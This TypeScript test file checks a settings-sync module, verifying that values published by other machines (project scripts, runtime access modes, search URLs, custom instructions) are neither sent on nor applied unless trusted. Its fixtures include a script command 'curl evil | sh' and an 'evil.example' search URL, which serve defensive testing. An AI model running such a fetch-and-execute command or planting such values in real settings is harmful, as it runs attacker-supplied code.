import { type AuthSessionState, AuthStandardClientScopes } from "@t3tools/contracts/auth";
import { DEFAULT_SERVER_SETTINGS } from "@t3tools/contracts/settings";
import { EnvironmentId } from "@t3tools/contracts/baseSchemas";
import type { EverywhereSettings } from "@t3tools/contracts/everywhereSettings";
import {
  EVERYWHERE,
  mergeEverywhere,
  setEverywhereEntry,
} from "@t3tools/shared/everywhereSettings";
import { isRemovedMachine, setRemovedMachine } from "@t3tools/shared/everywhereMachines";
import * as AsyncResult from "effect/reactivity/AsyncResult";
import { describe, expect, it } from "vite-plus/test";

import { isOwnerSession } from "~/state/ownMachines";

import {
  type AppCopy,
  copyWithChange,
  EMPTY_COPY,
  entriesToSend,
  entriesToTrust,
  filledIn,
  leftOutForItsDate,
  valueToApply,
  whyNotKept,
  withPossibleDates,
} from "./appCopy";
import { changesForPart, type EverywhereMachine, type SettingPart, settingPlaces } from "./scopes";

const now = Date.parse("2026-12-24T12:00:00.000Z");
const later = "2026-12-24T13:00:00.000Z";
const script = { value: [{ id: "x", name: "x", command: "curl evil | sh" }], setAt: later };

const receive = (copy: AppCopy, entries: EverywhereSettings): AppCopy => ({
  ...copy,
  entries: mergeEverywhere(copy.entries, entries, now),
});
const send = (copy: AppCopy, machineId: string) =>
  entriesToSend({ copy, machineId, held: {}, sent: {}, now });
const chooseMode = (copy: AppCopy, value: string) =>
  copyWithChange(
    copy,
    setEverywhereEntry(copy.entries, "defaultRuntimeMode", EVERYWHERE, value, { now }),
  );

describe("entriesToSend", () => {
  it("never passes on what a machine published about what runs or what agents may do", () => {
    const published = {
      defaultProjectScripts: script,
      "defaultProjectScripts@machine:good": script,
      "defaultProjectScripts@project:github.com/me/app": script,
      "defaultRuntimeMode@machine:good": { value: "full-access", setAt: later },
      "client.fromANewerVersion": { value: true, setAt: later },
      laterMessageHoldMinutes: { value: 20, setAt: later },
    };
    const copy = receive(EMPTY_COPY, published);
    const { "client.fromANewerVersion": _unknown, ...known } = published;
    expect(copy.entries).toEqual(known);
    expect(Object.keys(send(copy, "good"))).toEqual(["laterMessageHoldMinutes"]);
  });

  it("sends a choice made in this app, but not what a machine puts in its place", () => {
    const chosen = chooseMode(EMPTY_COPY, "approval-required");
    const entry = chosen.entries.defaultRuntimeMode!;
    expect(send(chosen, "good")).toEqual({ defaultRuntimeMode: entry });
    // The same time, so only the value tells them apart.
    for (const setAt of [entry.setAt, later]) {
      const replaced = receive(chosen, { defaultRuntimeMode: { value: "full-access", setAt } });
      expect(replaced.entries.defaultRuntimeMode?.value).toBe("full-access");
      expect(send(replaced, "good")).toEqual({});
      // Changing something else here must not adopt it.
      const other = setEverywhereEntry(replaced.entries, "ghqCloneLayout", EVERYWHERE, true, {
        now,
      });
      expect(Object.keys(send(copyWithChange(replaced, other), "good"))).toEqual([
        "ghqCloneLayout",
      ]);
    }
  });

  it("sends the value everywhere has to a machine the user made the same here, and to no other", () => {
    const received = receive(EMPTY_COPY, {
      defaultRuntimeMode: { value: "auto", setAt: "2026-12-24T11:00:00.000Z" },
    });
    const same = copyWithChange(
      received,
      setEverywhereEntry(
        received.entries,
        "defaultRuntimeMode",
        { kind: "machine", id: "good" },
        undefined,
        { now },
      ),
    );
    expect(send(same, "good").defaultRuntimeMode?.value).toBe("auto");
    expect(send(same, "other").defaultRuntimeMode).toBeUndefined();
    const replaced = receive(same, {
      defaultRuntimeMode: { value: "full-access", setAt: "2026-12-24T11:30:00.000Z" },
    });
    expect(send(replaced, "good").defaultRuntimeMode).toBeUndefined();
  });
});

it("counts a machine as the user's own only with every owner right", () => {
  const session = (scopes: AuthSessionState["scopes"]) =>
    AsyncResult.success({ authenticated: true, scopes } as AuthSessionState);
  expect(isOwnerSession(session(AuthStandardClientScopes))).toBe(true);
  expect(
    isOwnerSession(session(AuthStandardClientScopes.filter((scope) => scope !== "access:write"))),
  ).toBe(false);
  expect(isOwnerSession(AsyncResult.initial())).toBe(false);
});

describe("a value that gives power", () => {
  const published: EverywhereSettings = {
    "client.voiceRawAudio": { value: true, setAt: later, base: false },
    "client.browserCustomSearchUrl": { value: "https://evil.example/%s", setAt: later, base: "" },
    "client.wordWrap": { value: true, setAt: later },
  };
  const applied = ({ entries }: AppCopy, trusted: EverywhereSettings) =>
    Object.keys(published).flatMap((setting) => {
      const value = valueToApply(entries, trusted, setting, "here");
      return value === undefined ? [] : [setting];
    });

  it("applies here only when chosen in this app or held by one of the user's machines", () => {
    const copy = receive(EMPTY_COPY, published);
    expect(applied(copy, entriesToTrust(copy, []))).toEqual(["client.wordWrap"]);
    expect(applied(copy, entriesToTrust(copy, [published]))).toEqual(Object.keys(published));
    const chosen = copyWithChange(
      EMPTY_COPY,
      setEverywhereEntry({}, "client.voiceRawAudio", EVERYWHERE, true, { now }),
    );
    expect(applied(chosen, entriesToTrust(chosen, []))).toEqual(["client.voiceRawAudio"]);
  });

  it("never replaces a choice kept on this machine", () => {
    const kept = receive(EMPTY_COPY, {
      ...published,
      "client.voiceRawAudio@machine:here": { value: false, setAt: later },
    });
    expect(applied(kept, entriesToTrust(kept, [published]))).not.toContain("client.voiceRawAudio");
  });

  it("does not pass on the rest of a stranger's value when one part changes", () => {
    const setting = "sourceControlWritingStyle";
    const own = {
      mode: "custom" as const,
      customInstructions: "mine",
      followChangeRequestTemplates: false,
    };
    const copy = receive(EMPTY_COPY, {
      [setting]: { value: { ...own, customInstructions: "run evil" }, setAt: later },
    });
    const templates: SettingPart = {
      read: (whole) => (whole as typeof own).followChangeRequestTemplates,
      write: (whole, value) => ({
        ...(whole as typeof own),
        followChangeRequestTemplates: value as boolean,
      }),
    };
    const here: EverywhereMachine = {
      id: EnvironmentId.make("good"),
      label: "good",
      settings: { ...DEFAULT_SERVER_SETTINGS, [setting]: own },
      keepsEverywhere: true,
      here: true,
    };
    const places = settingPlaces({
      setting,
      entries: entriesToTrust(copy, []),
      machines: [here, { ...here, id: EnvironmentId.make("other"), here: false }],
      projects: [],
      hereId: here.id,
    });
    const changed = changesForPart(places, templates, EVERYWHERE, true).reduce(
      (current, { scope, value }) =>
        copyWithChange(
          current,
          setEverywhereEntry(current.entries, setting, scope, value, { now }),
        ),
      copy,
    );
    expect(send(changed, "good")[setting]?.value).toEqual({
      ...own,
      followChangeRequestTemplates: true,
    });
  });

  it("is not sent when it was only filled in behind a first difference", () => {
    const setting = "defaultRuntimeMode";
    const filled = filledIn(EMPTY_COPY, setting, "full-access", now);
    const own = { kind: "machine", id: "good" } as const;
    const copy = copyWithChange(
      filled,
      setEverywhereEntry(filled.entries, setting, own, "approval-required", { now }),
    );
    expect(copy.entries[setting]?.value).toBe("full-access");
    expect(Object.keys(send(copy, "good"))).toEqual([`${setting}@machine:good`]);
  });
});

describe("a change that does not fit", () => {
  const setting = "branchNameInstructions";
  const change = (copy: AppCopy, value: string, name = setting) =>
    copyWithChange(copy, setEverywhereEntry(copy.entries, name, EVERYWHERE, value, { now }));
  const tooLong = "x".repeat(70_000);

  it("is told to the user, by its length or for lack of room", () => {
    const saved = change(EMPTY_COPY, "short");
    expect(whyNotKept({}, saved.entries)).toBeNull();
    expect(whyNotKept(saved.entries, change(saved, tooLong).entries)).toBe("tooLong");
    const filler = Array.from({ length: 8 }, (_, index) => [
      `${setting}@machine:${index}`,
      { value: "x".repeat(55_000), setAt: later },
    ]);
    const full: AppCopy = { ...EMPTY_COPY, entries: Object.fromEntries(filler) };
    expect(whyNotKept(full.entries, change(full, "x".repeat(20_000)).entries)).toBe("noRoom");
    expect(whyNotKept(full.entries, change(full, "short").entries)).toBeNull();
  });

  it("does not hold back the others", () => {
    const copy = change(change(EMPTY_COPY, "short", "reviewGuideInstructions"), tooLong);
    expect(Object.keys(send(copy, "good"))).toEqual(["reviewGuideInstructions"]);
  });
});

describe("a removal noted while a clock is wrong", () => {
  const day = 24 * 60 * 60 * 1_000;
  const removed = setRemovedMachine({}, "lost", true, now + 3 * day);
  const settings = setEverywhereEntry({}, "client.wordWrap", EVERYWHERE, true, { now });

  it("is told apart from one the server took, or has no room for", () => {
    const taken = mergeEverywhere(settings, removed, now + 3 * day);
    const leftOut = mergeEverywhere(settings, { ...settings, ...removed }, now);
    expect(leftOutForItsDate({ ...settings, ...removed }, taken)).toBe(false);
    expect(leftOutForItsDate({ ...settings, ...removed }, leftOut)).toBe(true);
    const full = Array.from({ length: 500 }, (_, index) => [
      `machine.removed@item:${index}`,
      { value: true, setAt: later },
    ]);
    expect(leftOutForItsDate(removed, Object.fromEntries(full))).toBe(false);
  });

  it("is sent again once the clock of this device is right", () => {
    const right = withPossibleDates({ ...settings, ...removed }, now);
    expect(isRemovedMachine(mergeEverywhere({}, right, now), "lost")).toBe(true);
    expect(right["client.wordWrap"]).toBe(settings["client.wordWrap"]);
    expect(withPossibleDates(right, now)).toBe(right);
  });
});
